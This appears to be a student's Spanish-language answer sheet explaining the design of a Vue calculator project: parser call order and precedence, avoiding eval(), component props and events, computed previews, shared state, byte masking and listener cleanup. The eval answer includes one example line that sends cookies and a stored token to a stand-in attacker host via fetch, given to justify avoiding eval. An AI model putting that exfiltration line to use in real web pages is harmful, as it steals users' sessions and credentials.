# Respuestas

1. **Explica, con el ejemplo `2+3*4`, en qué orden se llaman las funciones de tu analizador y por qué el resultado es 14 y no 20.**

   En [`src/lib/parser.js`](src/lib/parser.js), `evaluar('2+3*4')` llama primero a `tokenizar('2+3*4')` (generando los tokens `2`, `+`, `3`, `*`, `4`) e inicia el análisis descendente recursivo llamando a `expresion()`:
   1. `expresion()` llama a `termino()`, que desciende por `unario()` → `potencia()` → `postfijo()` → `primario()` para leer el número `2`. Como el siguiente token es `+` (y no `*`, `/` ni `mod`), `termino()` devuelve `2` a `expresion()`.
   2. `expresion()` detecta el operador `+`, avanza el índice y vuelve a llamar a `termino()` para evaluar el operando derecho.
   3. Ese segundo `termino()` desciende por `unario()` → `potencia()` → `postfijo()` → `primario()` para leer `3`; dentro de su bucle `while` encuentra `*`, lo consume y llama de nuevo a `unario()` → `potencia()` → `postfijo()` → `primario()` para leer `4`. Calcula `3 * 4 = 12` y devuelve `12` a `expresion()`.
   4. Por último, `expresion()` suma `2 + 12 = 14`.

   El resultado es `14` y no `20` porque la gramática codifica la precedencia de operadores en niveles de llamada: `expresion()` (menor precedencia: `+` y `-`) delega cada operando en `termino()` (mayor precedencia: `*`, `/` y `mod`), de modo que `3*4` se evalúa completo antes de ejecutar la suma.

2. **¿Por qué no se usa `eval()`? Escribe un ejemplo de texto que sería peligroso pasarle a `eval` en una web.**

   No se usa `eval()` porque ejecuta cualquier código JavaScript arbitrario con los mismos permisos que la propia página (acceso al DOM, `localStorage`, cookies accesibles desde JS, peticiones `fetch`, etc.), lo que supone un riesgo grave de XSS / ejecución de código si la entrada puede ser manipulada por un usuario o tercero. Además, `eval()` impediría aplicar las reglas propias de la calculadora (`RAD`/`DEG`, `Ans`, `mod`, multiplicación implícita o mensajes de error controlados).

   Ejemplo peligroso:

   ```js
   fetch('https://atacante.example/robar?datos=' + encodeURIComponent(document.cookie + localStorage.getItem('token')))
   ```

   En cambio, `tokenizar()` y `primario()` solo admiten números, operadores matemáticos, paréntesis, comas y nombres registrados en `funciones` o constantes (`pi`, `e`, `ans`), lanzando un error ante cualquier carácter o identificador desconocido.

3. **¿Qué datos recibe `BotonCalc` por props y qué emite? ¿Por qué el botón no modifica él mismo la expresión?**

   En [`src/components/BotonCalc.vue`](src/components/BotonCalc.vue):
   - **Props:** `etiqueta` (`String`, obligatoria), `tipo` (`String`, por defecto `'numero'`, validado entre `'numero'`, `'operador'`, `'funcion'`, `'igual'`, `'borrar'` y `'memoria'`) y `desactivado` (`Boolean`, por defecto `false`).
   - **Emits:** emite `'pulsar'` (sin payload, desde `emitirPulsar()` cuando `!props.desactivado`).

   No modifica él mismo la expresión para mantener la separación de responsabilidades y el flujo unidireccional de datos de Vue (*props* hacia abajo, eventos hacia arriba). Al ser un componente de presentación reutilizable en `TecladoBasico`, `TecladoCientifico` y `PanelProgramador`, cada componente padre o `App.vue` decide qué hacer al recibir `@pulsar` (añadir a la expresión, calcular `=`, borrar, cambiar de base o alternar `DEG/RAD`).

4. **¿Qué diferencia hay entre la vista previa (un `computed`) y el resultado guardado al pulsar `=`? ¿Cuándo se recalcula el `computed`?**

   En [`src/composables/useCalculadora.js`](src/composables/useCalculadora.js):
   - **Vista previa (`vistaPrevia`):** es un `computed` de solo lectura que evalúa `expresion.value` sobre la marcha sin modificar `ans`, sin cerrar paréntesis pendientes, sin registrar nada en el historial y devolviendo `null` en silencio si la expresión es incompleta o inválida (salvo cuando `esIgual.value && resultadoCalculado.value !== null`, en cuyo caso devuelve `resultadoCalculado.value`).
   - **Resultado al pulsar `=` (`calcular()`):** cierra automáticamente los paréntesis abiertos (`cerrarParentesisPendientes`), evalúa la expresión, guarda el resultado en `ans.value` y `resultadoCalculado.value`, marca `esIgual.value = true`, muestra el error en `error.value` si falla y, desde `App.vue`, registra la operación en `useHistorial`.
   - **Recálculo del `computed`:** `vistaPrevia` se recalcula automáticamente cada vez que cambia alguna de sus dependencias reactivas (`expresion.value`, `angulo.value`, `ans.value`, `esIgual.value` o `resultadoCalculado.value`) y se accede a su valor.

5. **¿Cómo consigues que la memoria y el historial sean los mismos en todos los modos?**

   En [`src/composables/useMemoria.js`](src/composables/useMemoria.js) (`const memoria = ref(0)`) y [`src/composables/useHistorial.js`](src/composables/useHistorial.js) (`const historial = ref([])`), los `ref` están declarados a nivel de módulo, fuera de las funciones `useMemoria()` y `useHistorial()`. Así forman un estado compartido (singleton) en toda la aplicación, sin importar qué componente los invoque. Además, `PanelMemoria` y `PanelHistorial` permanecen montados en `App.vue` fuera del `v-if / v-else-if` de modos, y `App.vue` adapta la lectura de `resultadoActual`, el registro en historial y la inserción de valores según el modo activo.

6. **En `BYTE`, ¿por qué `255` y `−1` son el mismo valor? ¿Qué hace exactamente la máscara después de una operación?**

   En [`src/lib/programador.js`](src/lib/programador.js), `BYTE` trabaja con `bits = 8` (256 valores posibles, de `0` a `255`). En representación de complemento a dos de 8 bits, el patrón `11111111` (`0xFF`) equivale a `255` sin signo y a `−1` con signo: `interpretarConSigno(255n, 8)` comprueba el bit de signo (`1n << 7n = 128n`) y, al estar activo, devuelve `255n - 256n = -1n`.

   **Qué hace la máscara (`aplicarMascara(valor, bits)`):** aplica la operación bit a bit `valor & ((1n << BigInt(bits)) - 1n)` (en `BYTE`, `valor & 255n` o `0xFFn`). Esto conserva únicamente los `bits` menos significativos y descarta los bits superiores de desbordamiento o de signo de un `BigInt` negativo, manteniendo siempre el valor dentro del ancho de palabra seleccionado (aritmética módulo $2^{\text{bits}}$).

7. **¿Por qué hay que quitar el `keydown` en `onUnmounted`? ¿Qué pasaría si no se quitara?**

   En [`src/App.vue`](src/App.vue#L253-L259), el evento `keydown` se registra sobre el objeto global `window` (`window.addEventListener('keydown', manejarKeydown)`), cuyo ciclo de vida es independiente del componente. Quitarlo en `onUnmounted` con `window.removeEventListener('keydown', manejarKeydown)` limpia el listener cuando el componente se destruye.

   Si no se quitara, se produciría una fuga de memoria (el listener y las referencias al estado del componente seguirían activos tras desmontarse) y, si el componente se volviera a montar (por ejemplo, con HMR en desarrollo o al navegar entre vistas), se acumularían varios listeners ejecutando `manejarKeydown` múltiples veces por cada tecla pulsada.
